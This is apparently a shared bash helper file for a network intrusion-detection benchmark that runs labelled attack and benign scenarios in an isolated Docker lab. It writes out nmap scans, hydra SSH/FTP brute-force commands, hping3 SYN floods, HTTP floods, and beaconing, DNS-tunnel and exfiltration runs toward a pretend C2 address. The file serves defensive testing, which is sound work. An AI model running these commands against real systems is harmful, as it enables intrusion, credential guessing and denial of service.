# shellcheck shell=bash
# Shared helpers of the CyberTron benchmark scripts (run_scenarios.sh, adaptivity_demo.sh).
# Source it; do not run it. The caller sets these globals before using the helpers:
#   BENCH_DIR REPO_ROOT LAB_DIR LAB_STATE_DIR LAB(array) WORK CONSOLE API AGENT_CONSOLE TS BUILD GAP
#   and, for the console helpers, EMAIL / PASSWORD (may be empty -> reuse or create a user).
# The helpers set JWT, AGENT_ID and S_* (scenario spec) as documented per function.
#
# SAFETY: every scenario targets lab addresses only (10.77.0.0/16 and the pretend-internet
# 100.66.0.0/16: internal Docker networks with no gateway). Never change the targets to real hosts. See benchmark/README.md.

# Scenario order is the source-IP index (10.77.<repeat>.<100+index>): append new ones at the end.
# shellcheck disable=SC2034  # used by the sourcing scripts
ALL_SCENARIOS=(benign_web benign_ssh port_scan service_scan ssh_bruteforce syn_flood
  http_flood beaconing exfiltration dns_tunnel
  ssh_bruteforce_slow ftp_bruteforce port_scan_connect port_scan_slow udp_scan syn_flood_ssh
  http_flood_slow beacon_slow_http beacon_tls beacon_udp dns_tunnel_b32 dns_tunnel_short
  exfil_chunked exfil_drip
  benign_periodic benign_backup benign_dns_heavy benign_ssh_admin
  ftp_bruteforce_fast http_flood_sustained benign_ftp)

# Variant sets (docs/CONTRACT.md "Evaluation protocol"). dev = what detectors may be tuned on;
# test = held-out variants with different rates/intervals/ports/domains/protocols, only for final
# scoring; benign = normal traffic incl. look-alikes of each attack (false positives count).
# shellcheck disable=SC2034
DEV_SCENARIOS=(port_scan service_scan ssh_bruteforce syn_flood http_flood beaconing exfiltration dns_tunnel
  ftp_bruteforce_fast http_flood_sustained)
# shellcheck disable=SC2034
TEST_SCENARIOS=(ssh_bruteforce_slow ftp_bruteforce port_scan_connect port_scan_slow udp_scan
  syn_flood_ssh http_flood_slow beacon_slow_http beacon_tls beacon_udp dns_tunnel_b32
  dns_tunnel_short exfil_chunked exfil_drip)
# shellcheck disable=SC2034
BENIGN_SCENARIOS=(benign_web benign_ssh benign_periodic benign_backup benign_dns_heavy benign_ssh_admin
  benign_ftp)

# Lab addresses (fixed in lab/docker-compose.yml).
#   lab 10.77.0.0/16: victim .0.10, client .0.20, attacker .0.66, router .0.254 (home DNS)
#   ext 100.66.0.0/16 (pretend internet, behind the router): c2 .0.99, backup .0.50, cloud (NTP/updates)
#   .0.80; exfiltration drops 100.66.<repeat>.<100+index> (an alias added to c2 for that run only)
VICTIM_IP=10.77.0.10
ROUTER_IP=10.77.0.254
C2_IP=100.66.0.99
BACKUP_IP=100.66.0.50
CLOUD_IP=100.66.0.80
EXT_PREFIX=100.66.
LAB_PASSWORD=sunshine      # lab-only weak password of `labuser` on the victim (see victim.Dockerfile)
SEED=${SEED:-1}            # base seed of the scenario scripts' jitter/payload RNGs (run_scenarios.sh --seed)
# attack_log.csv columns (score.py reads them by name; adaptivity_demo.sh reads column 6 = target_ip)
# shellcheck disable=SC2034
ATTACK_LOG_HEADER="scenario,label,start_utc,end_utc,attacker_ip,target_ip,command,set,src_alias,peers,seed"

log() { printf '\033[1;36m[bench %s]\033[0m %s\n' "$(date +%H:%M:%S)" "$*" >&2; }
die() { printf '\033[1;31m[bench] ERROR:\033[0m %s\n' "$*" >&2; exit 1; }

now_utc() { python3 -c 'import datetime as d; print(d.datetime.now(d.timezone.utc).isoformat(timespec="milliseconds").replace("+00:00","Z"))'; }
json_get() { python3 -c 'import json,sys; d=json.load(sys.stdin); print(eval(sys.argv[1]))' "$1"; }

# api <METHOD> <path> [json-body] -> body on stdout; fails on non-2xx
api() {
  local method="$1" path="$2" body="${3:-}" code
  local args=(-sS -o "$WORK/resp" -w '%{http_code}' -X "$method" "$API$path" -H 'Accept: application/json')
  [[ -n "$body" ]] && args+=(-H 'Content-Type: application/json' --data "$body")
  [[ -n "${JWT:-}" ]] && args+=(-H "Authorization: Bearer $JWT")
  local attempt
  for attempt in 1 2 3 4 5 6 7 8; do  # ride out console restarts (connection refused / 502 / 503)
    code="$(curl "${args[@]}")" || code=000
    [[ "$code" == 000 || "$code" == 5* || "$code" == 429 ]] || break
    if (( attempt < 8 )); then
      if [[ "$code" == 429 ]]; then log "  console rate limit on $path; waiting 15s"; sleep 15
      else sleep $(( attempt * 2 )); fi
    fi
  done
  [[ "$code" != 000 ]] || die "curl $method $path failed (is the console up at $CONSOLE?)"
  [[ "$code" == 2* ]] || die "$method $path -> HTTP $code: $(head -c 300 "$WORK/resp")"
  cat "$WORK/resp"
}

# lab_exec <service> <shell-command>  (runs as root inside the lab container)
lab_exec() { "${LAB[@]}" exec -T "$1" bash -c "$2"; }

# Give a container a per-scenario source IP on its lab NIC and route traffic to each <dst> from it
# (ext hosts via the lab router, lab hosts on-link).
# Unique source IPs make attribution exact and stop the console's alert de-duplication
# (one alert per src/dst/tier/kind per window) from hiding a later scenario's detection.
# shellcheck disable=SC2016  # expanded inside the container, not here
SRC_SETUP='lif=$(ip -o -4 addr show | awk '"'"'$4 ~ /^10\.77\./ {print $2; exit}'"'"'); lif=${lif%%@*}'
# shellcheck disable=SC2016
EXT_SETUP='eif=$(ip -o -4 addr show | awk '"'"'$4 ~ /^100\.66\./ {print $2; exit}'"'"'); eif=${eif%%@*}'
set_source() { # <service> <alias> <dst>...
  local svc="$1" alias_ip="$2" d cmd
  shift 2
  cmd="$SRC_SETUP; ip addr add $alias_ip/16 dev \$lif 2>/dev/null || true"
  for d in "$@"; do
    if [[ "$d" == "$EXT_PREFIX"* ]]; then
      cmd+="; ip route replace $d/32 via $ROUTER_IP dev \$lif src $alias_ip"
    else
      cmd+="; ip route replace $d/32 dev \$lif src $alias_ip"
    fi
  done
  lab_exec "$svc" "$cmd"
}
clear_source() { # <service> <alias> <dst>...
  local svc="$1" alias_ip="$2" d cmd="$SRC_SETUP"
  shift 2
  for d in "$@"; do cmd+="; ip route del $d/32 2>/dev/null || true"; done
  lab_exec "$svc" "$cmd; ip addr del $alias_ip/16 dev \$lif 2>/dev/null || true" || true
  # victim: restore the default path to the pretend internet for its own (non-scenario) traffic
  [[ "$svc" == victim ]] && lab_exec victim "$SRC_SETUP; ip route replace ${EXT_PREFIX}0.0/16 via $ROUTER_IP dev \$lif" || true
}

# scenario_set <name> -> dev | test | benign
scenario_set() {
  local s
  for s in "${DEV_SCENARIOS[@]}"; do [[ "$s" == "$1" ]] && { echo dev; return; }; done
  for s in "${TEST_SCENARIOS[@]}"; do [[ "$s" == "$1" ]] && { echo test; return; }; done
  echo benign
}

# scenario_spec <name> <src_alias> [seed]
#   -> sets S_LABEL S_SERVICE S_ATTACKER S_TARGET S_PEERS(array, routed from the alias) S_TIMEOUT S_CMD
# Attacker-side scenarios: the alias is the attacker. Victim-side ("compromised device" / benign
# device traffic): the alias is the victim, S_ATTACKER is the remote peer (C2/backup/cloud/resolver).
scenario_spec() {
  local name="$1" src="$2" seed="${3:-$SEED}"
  S_SERVICE=attacker; S_LABEL=attack; S_ATTACKER="$src"; S_TARGET="$VICTIM_IP"; S_PEERS=("$VICTIM_IP")
  S_TIMEOUT=120; S_DROP=""
  local py="python3 /lab"
  # Exfiltration goes to a per-run "drop" address on the C2 host (100.66.<repeat>.<100+index>):
  # the console only flags uploads to a destination the device has not talked to in 24 h, and the
  # C2's main address is already familiar from the beaconing scenarios.
  # adaptivity_demo.sh sets EXFIL_TO_C2=1: its story is "block the C2", so exfil goes to the C2 itself.
  local drop="${EXT_PREFIX}${src#10.77.}"
  [[ "${EXFIL_TO_C2:-0}" == 1 ]] && drop="$C2_IP"
  case "$name" in
    # ------------------------------------------------------------------ benign (client -> victim)
    benign_web) S_SERVICE=client; S_LABEL=benign
      S_CMD="/lab/benign_web.sh $VICTIM_IP 40 $seed" ;;
    benign_ssh) S_SERVICE=client; S_LABEL=benign
      S_CMD="/lab/benign_ssh.sh $VICTIM_IP 5 $LAB_PASSWORD $seed" ;;
    benign_ssh_admin) S_SERVICE=client; S_LABEL=benign; S_TIMEOUT=200
      S_CMD="/lab/benign_ssh.sh $VICTIM_IP 5 $LAB_PASSWORD $seed 20 30" ;;
    benign_ftp) S_SERVICE=client; S_LABEL=benign; S_TIMEOUT=150   # brute-force look-alike on port 21
      S_CMD="/lab/benign_ftp.sh $VICTIM_IP 8 $LAB_PASSWORD $seed" ;;
    # ------------------------------------------------------------------ dev attacks
    port_scan)
      S_CMD="nmap -sS -Pn -n -T4 --max-rate 400 --top-ports 1000 -e eth0 -S $src $VICTIM_IP" ;;
    service_scan)
      S_CMD="nmap -sV -Pn -n -T4 -p 21,22,25,80,443,3306,8080 -e eth0 -S $src $VICTIM_IP" ;;
    ssh_bruteforce)
      S_CMD="timeout 60 hydra -I -q -L /lab/users.txt -P /lab/passwords.txt -t 4 -f ssh://$VICTIM_IP || true" ;;
    syn_flood)
      S_CMD="timeout 40 hping3 -q -I eth0 -S -p 80 -i u2000 -c 10000 -a $src $VICTIM_IP || true" ;;
    http_flood)
      S_CMD="ab -q -n 4000 -c 20 -s 10 http://$VICTIM_IP/ | grep -E 'Complete requests|Requests per second' || true" ;;
    ftp_bruteforce_fast)   # dev FTP brute force: 4 threads, dev wordlists, max 60 s (test: -t 2, test lists)
      S_CMD="timeout 60 hydra -I -q -L /lab/users.txt -P /lab/passwords.txt -t 4 -f ftp://$VICTIM_IP || true" ;;
    http_flood_sustained) S_TIMEOUT=90   # dev: ~15-20 new HTTP connections/s for ~40 s (curl, no keep-alive)
      S_CMD="/lab/http_flood.sh $VICTIM_IP 700 0.05" ;;
    # ------------------------------------------------------------------ test attacks (attacker side)
    ssh_bruteforce_slow) S_TIMEOUT=170   # 1 thread, 3 s between connects, other users/passwords
      S_CMD="timeout 150 hydra -I -q -L /lab/users_test.txt -P /lab/passwords_test.txt -t 1 -W 3 -f ssh://$VICTIM_IP || true" ;;
    ftp_bruteforce)   # vsftpd on the victim, port 21
      S_CMD="timeout 90 hydra -I -q -L /lab/users_test.txt -P /lab/passwords_test.txt -t 2 -f ftp://$VICTIM_IP || true" ;;
    port_scan_connect)   # full TCP connect() scan (no raw packets; source via the alias route)
      S_CMD="nmap -sT -Pn -n -T4 --max-rate 300 --top-ports 1000 $VICTIM_IP | tail -n 3" ;;
    port_scan_slow) S_TIMEOUT=200   # -T2 "polite": ~0.4 s between probes
      S_CMD="nmap -sS -Pn -n -T2 --top-ports 150 -e eth0 -S $src $VICTIM_IP | tail -n 3" ;;
    udp_scan) S_TIMEOUT=140
      S_CMD="nmap -sU -Pn -n -T4 --top-ports 50 --max-retries 1 --host-timeout 110s -e eth0 -S $src $VICTIM_IP | tail -n 3" ;;
    syn_flood_ssh)   # other port, half the rate
      S_CMD="timeout 40 hping3 -q -I eth0 -S -p 22 -i u4000 -c 6000 -a $src $VICTIM_IP || true" ;;
    http_flood_slow)   # fewer workers, other page
      S_CMD="ab -q -n 1500 -c 4 -s 10 http://$VICTIM_IP/about.html | grep -E 'Complete requests|Requests per second' || true" ;;
    # ------------------------------------------------------------------ victim -> pretend internet
    beaconing) S_TIMEOUT=240   # dev: HTTP every 5 s +-20 % for 200 s
      S_CMD="$py/beacon.py --c2 $C2_IP --duration 200 --interval 5 --jitter 0.2 --proto http --seed $seed" ;;
    exfiltration)   # dev: 20 MB in 1 MB HTTP POSTs to :80
      S_CMD="$py/exfil.py --host $drop --mode http --port 80 --total-mb 20 --chunk-kb 1024 --interval 0.5 --seed $seed" ;;
    dns_tunnel)   # dev: hex labels, 8 qps, TXT, one domain
      S_CMD="$py/dns_tunnel.py --server $C2_IP --duration 40 --rate 8 --domain t.exfil-lab.test --encoding hex --label-len 60 --bytes-per-query 60 --qtypes TXT --seed $seed" ;;
    beacon_slow_http) S_TIMEOUT=290
      S_CMD="$py/beacon.py --c2 $C2_IP --duration 250 --interval 30 --jitter 0.1 --proto http --path /api/v2/status --seed $seed" ;;
    beacon_tls) S_TIMEOUT=290
      S_CMD="$py/beacon.py --c2 $C2_IP --duration 250 --interval 30 --jitter 0.1 --proto tcp --port 443 --seed $seed" ;;
    beacon_udp) S_TIMEOUT=290
      S_CMD="$py/beacon.py --c2 $C2_IP --duration 250 --interval 30 --jitter 0.1 --proto udp --port 4500 --seed $seed" ;;
    dns_tunnel_b32) S_TIMEOUT=130   # base32, other domain, 2 qps
      S_CMD="$py/dns_tunnel.py --server $C2_IP --duration 90 --rate 2 --domain q.sync-cache.example --encoding b32 --label-len 50 --bytes-per-query 50 --qtypes TXT --seed $seed" ;;
    dns_tunnel_short) S_TIMEOUT=190   # 20-char labels (below a 25-char length rule), mixed qtypes, 1 qps
      S_CMD="$py/dns_tunnel.py --server $C2_IP --duration 150 --rate 1 --domain api.weather-feed.example --encoding b32 --label-len 20 --bytes-per-query 12 --qtypes A,AAAA,CNAME,MX --seed $seed" ;;
    exfil_chunked) S_TIMEOUT=400   # 60 MB, 2 MB POSTs every ~10 s for ~5 min, port 8080
      S_CMD="$py/exfil.py --host $drop --mode http --port 8080 --total-mb 60 --chunk-kb 2048 --interval 9.5 --jitter 0.2 --seed $seed" ;;
    exfil_drip) S_TIMEOUT=290   # ~15 MB as 256 KB HTTPS-like sessions every ~4 s for 4 min
      S_CMD="$py/exfil.py --host $drop --mode tcp --port 443 --total-mb 100 --chunk-kb 256 --interval 4 --jitter 0.25 --duration 240 --seed $seed" ;;
    benign_periodic) S_LABEL=benign; S_TIMEOUT=450   # NTP every 64 s + update check every ~3 min
      S_CMD="$py/periodic.py --ntp $CLOUD_IP --updates $CLOUD_IP --duration 420 --seed $seed" ;;
    benign_backup) S_LABEL=benign; S_TIMEOUT=240   # 80 MB cloud backup: 4 x 20 MB at ~900 KB/s
      S_CMD="$py/exfil.py --host $BACKUP_IP --mode tcp --port 443 --total-mb 80 --chunk-kb 20480 --rate-kbps 900 --interval 3 --jitter 0.3 --seed $seed" ;;
    benign_dns_heavy) S_LABEL=benign; S_TIMEOUT=160   # 200 distinct normal names via the home resolver
      S_CMD="$py/benign_dns.py --server $ROUTER_IP --count 200 --duration 100 --seed $seed" ;;
    *) die "no spec for scenario $name" ;;
  esac
  # Victim-side scenarios: the alias lives on the victim, the peer is outside.
  case "$name" in
    beacon* | exfil* | dns_tunnel* | benign_periodic | benign_backup | benign_dns_heavy)
      S_SERVICE=victim; S_TARGET="$src"
      case "$name" in
        benign_periodic) S_PEERS=("$CLOUD_IP") ;;
        benign_backup) S_PEERS=("$BACKUP_IP") ;;
        benign_dns_heavy) S_PEERS=("$ROUTER_IP") ;;
        exfil*) S_PEERS=("$drop"); [[ "$drop" == "$C2_IP" ]] || S_DROP="$drop" ;;
        *) S_PEERS=("$C2_IP") ;;
      esac
      S_ATTACKER="${S_PEERS[0]}" ;;
  esac
}

csv_quote() { local s="${1//\"/\"\"}"; printf '"%s"' "$s"; }

# check_scenarios <name>... : die on a name that is not in ALL_SCENARIOS
check_scenarios() {
  local s
  for s in "$@"; do
    [[ " ${ALL_SCENARIOS[*]} " == *" $s "* ]] || die "unknown scenario '$s' (known: ${ALL_SCENARIOS[*]})"
  done
}

# preflight: docker + python + console health
preflight() {
  command -v docker >/dev/null || die "docker is required"
  command -v python3 >/dev/null || die "python3 is required"
  docker info >/dev/null 2>&1 || die "docker daemon is not running"
  log "console: $CONSOLE (victim agent uses $AGENT_CONSOLE)"
  api GET /health >/dev/null
}

# console_login: reuse/create the benchmark user (EMAIL/PASSWORD), log in -> sets JWT,
# saves benchmark/lab/.bench-credentials.
console_login() {
  CRED_FILE="${CRED_FILE:-$LAB_DIR/.bench-credentials}"
  if [[ -z "$EMAIL" && -f "$CRED_FILE" ]]; then
    # Reuse the benchmark user of a previous run on the same console (registration is rate
    # limited to 5/hour/IP). Each run enrols a fresh agent and is scored by agent_id only.
    local prev_console
    prev_console="$(sed -n 's/^BENCH_CONSOLE=//p' "$CRED_FILE")"
    if [[ "$prev_console" == "$CONSOLE" ]]; then
      EMAIL="$(sed -n 's/^BENCH_EMAIL=//p' "$CRED_FILE")"
      PASSWORD="$(sed -n 's/^BENCH_PASSWORD=//p' "$CRED_FILE")"
      log "reusing benchmark console user $EMAIL (delete $CRED_FILE to create a new one)"
    fi
  fi
  if [[ -z "$EMAIL" ]]; then
    EMAIL="bench-$TS-$(python3 -c 'import secrets; print(secrets.token_hex(3))')@example.com"
    PASSWORD="bench-$(python3 -c 'import secrets; print(secrets.token_urlsafe(12))')"
    JWT=""
    api POST /auth/register "{\"email\":\"$EMAIL\",\"password\":\"$PASSWORD\"}" >/dev/null
    log "created throwaway console user $EMAIL"
  fi
  [[ -n "$PASSWORD" ]] || die "--email needs --password"
  JWT=""
  JWT="$(api POST /auth/login "{\"email\":\"$EMAIL\",\"password\":\"$PASSWORD\"}" | json_get 'd["access_token"]')"
  # Saved (gitignored, 0600): reused by the next run and needed to re-score (README "Re-scoring").
  ( umask 077; mkdir -p "$LAB_STATE_DIR"; printf 'BENCH_EMAIL=%s\nBENCH_PASSWORD=%s\nBENCH_CONSOLE=%s\n' \
      "$EMAIL" "$PASSWORD" "$CONSOLE" >"$CRED_FILE" )
}

# lab_up_and_enroll: (re)start the lab, enrol a fresh victim agent, wait until it ships flows,
# then stay quiet for GAP seconds. Sets AGENT_ID.
lab_up_and_enroll() {
  local enroll_token online=0 flows=0
  enroll_token="$(api POST /agents/enrollment-tokens '{}' | json_get 'd["token"]')"
  rm -rf "$LAB_STATE_DIR"
  mkdir -p "$LAB_STATE_DIR/etc"
  "${LAB[@]}" down -v --remove-orphans >/dev/null 2>&1 || true
  if [[ $BUILD -eq 1 ]]; then
    log "building lab images (first run takes a few minutes)"
    "${LAB[@]}" build -q
  fi
  log "starting lab containers"
  "${LAB[@]}" up -d --no-build >/dev/null

  log "enrolling the victim agent"
  lab_exec victim "cybertron-agent enroll --console '$AGENT_CONSOLE' --token '$enroll_token' \
    --name 'lab-victim-$TS' --config /etc/cybertron/enroll.json >/dev/null && python3 - <<'PY'
import json, os
p = '/etc/cybertron/enroll.json'
cfg = json.load(open(p))
cfg['flush_interval_s'] = 2
json.dump(cfg, open(p, 'w'), indent=2)
os.replace(p, '/etc/cybertron/agent.json')
PY"
  AGENT_ID="$(json_get 'd["agent_id"]' <"$LAB_STATE_DIR/etc/agent.json")"
  printf 'BENCH_AGENT_ID=%s\n' "$AGENT_ID" >>"$CRED_FILE"
  log "agent $AGENT_ID enrolled"

  log "warming up: waiting for the agent to come online and ship its first flows"
  for _ in $(seq 1 60); do
    lab_exec client "curl -s -o /dev/null --max-time 3 http://$VICTIM_IP/ || true"
    online="$(api GET /agents | json_get "sum(1 for a in d if a['id']=='$AGENT_ID' and a['online'])")"
    flows="$(api GET "/flows?limit=1&agent_id=$AGENT_ID" | json_get 'len(d)')"
    [[ "$online" == "1" && "$flows" -ge 1 ]] && break
    sleep 5
  done
  [[ "$online" == "1" && "${flows:-0}" -ge 1 ]] || {
    "${LAB[@]}" logs --tail 40 victim >&2 || true
    die "agent did not come online / ship flows within 5 min"
  }
  # The household's backup client checks in with its provider (from the victim's own address, not a
  # scored alias), so the backup host is a *familiar* destination before benign_backup runs, as a
  # real daily backup target would be. The console only flags big uploads to new destinations.
  lab_exec victim "python3 /lab/exfil.py --host $BACKUP_IP --mode tcp --port 443 --total-mb 0.05 --chunk-kb 50" \
    >/dev/null 2>&1 || log "  (backup check-in failed; benign_backup will look like a first-ever backup)"
  log "agent online and shipping; quiet period ${GAP}s before the first scenario"
  sleep "$GAP"
}

# run_scenario <name> <repeat-octet> <attack_log> <progress-label>
# Runs one scenario from its own alias 10.77.<octet>.<100+index> and appends its window to the log.
run_scenario() {
  local name="$1" r="$2" attack_log="$3" label="$4" idx=0 i alias_ip start end seed
  for i in "${!ALL_SCENARIOS[@]}"; do [[ "${ALL_SCENARIOS[$i]}" == "$name" ]] && idx=$i; done
  alias_ip="10.77.$r.$(( 100 + idx ))"
  seed=$(( SEED * 10000 + r * 100 + idx ))   # reproducible jitter/payloads per scenario and repeat
  scenario_spec "$name" "$alias_ip" "$seed"
  log "$label $name ($S_LABEL, $(scenario_set "$name")) from $alias_ip via $S_SERVICE"
  set_source "$S_SERVICE" "$alias_ip" "${S_PEERS[@]}"
  [[ -n "$S_DROP" ]] && lab_exec c2 "$EXT_SETUP; ip addr add $S_DROP/32 dev \$eif 2>/dev/null || true"
  start="$(now_utc)"
  if ! lab_exec "$S_SERVICE" "timeout $S_TIMEOUT bash -c $(printf '%q' "$S_CMD")" >"$WORK/scn.out" 2>&1; then
    log "  (command exited non-zero; continuing)"
  fi
  end="$(now_utc)"
  sed 's/^/    | /' "$WORK/scn.out" | tail -n 4 >&2
  clear_source "$S_SERVICE" "$alias_ip" "${S_PEERS[@]}"
  [[ -n "$S_DROP" ]] && { lab_exec c2 "$EXT_SETUP; ip addr del $S_DROP/32 dev \$eif 2>/dev/null || true" || true; }
  printf '%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s\n' "$name" "$S_LABEL" "$start" "$end" "$S_ATTACKER" "$S_TARGET" \
    "$(csv_quote "$S_SERVICE: $S_CMD")" "$(scenario_set "$name")" "$alias_ip" "${S_PEERS[*]}" "$seed" >>"$attack_log"
}

# resolve_source auto|api|db -> prints api or db (db for a localhost console with deploy/ running)
resolve_source() {
  local src="$1"
  if [[ "$src" == "auto" ]]; then
    src=api
    if [[ "$CONSOLE" =~ ://(localhost|127\.0\.0\.1)([:/]|$) ]] &&
      [[ -n "$(docker compose -f "$REPO_ROOT/deploy/docker-compose.yml" ps -q postgres 2>/dev/null)" ]]; then
      src=db
    fi
  fi
  printf '%s' "$src"
}

# py_charts <script> [args...]: run a Python script with matplotlib if we can get it
# (host matplotlib, else `uv run --with matplotlib`), else plain python3 (charts skipped).
py_charts() {
  if python3 -c 'import matplotlib' 2>/dev/null; then
    python3 "$@"
  elif command -v uv >/dev/null 2>&1; then
    uv run -q --no-project --python 3.12 --with matplotlib==3.11.2 python "$@" || python3 "$@"
  else
    python3 "$@"
  fi
}
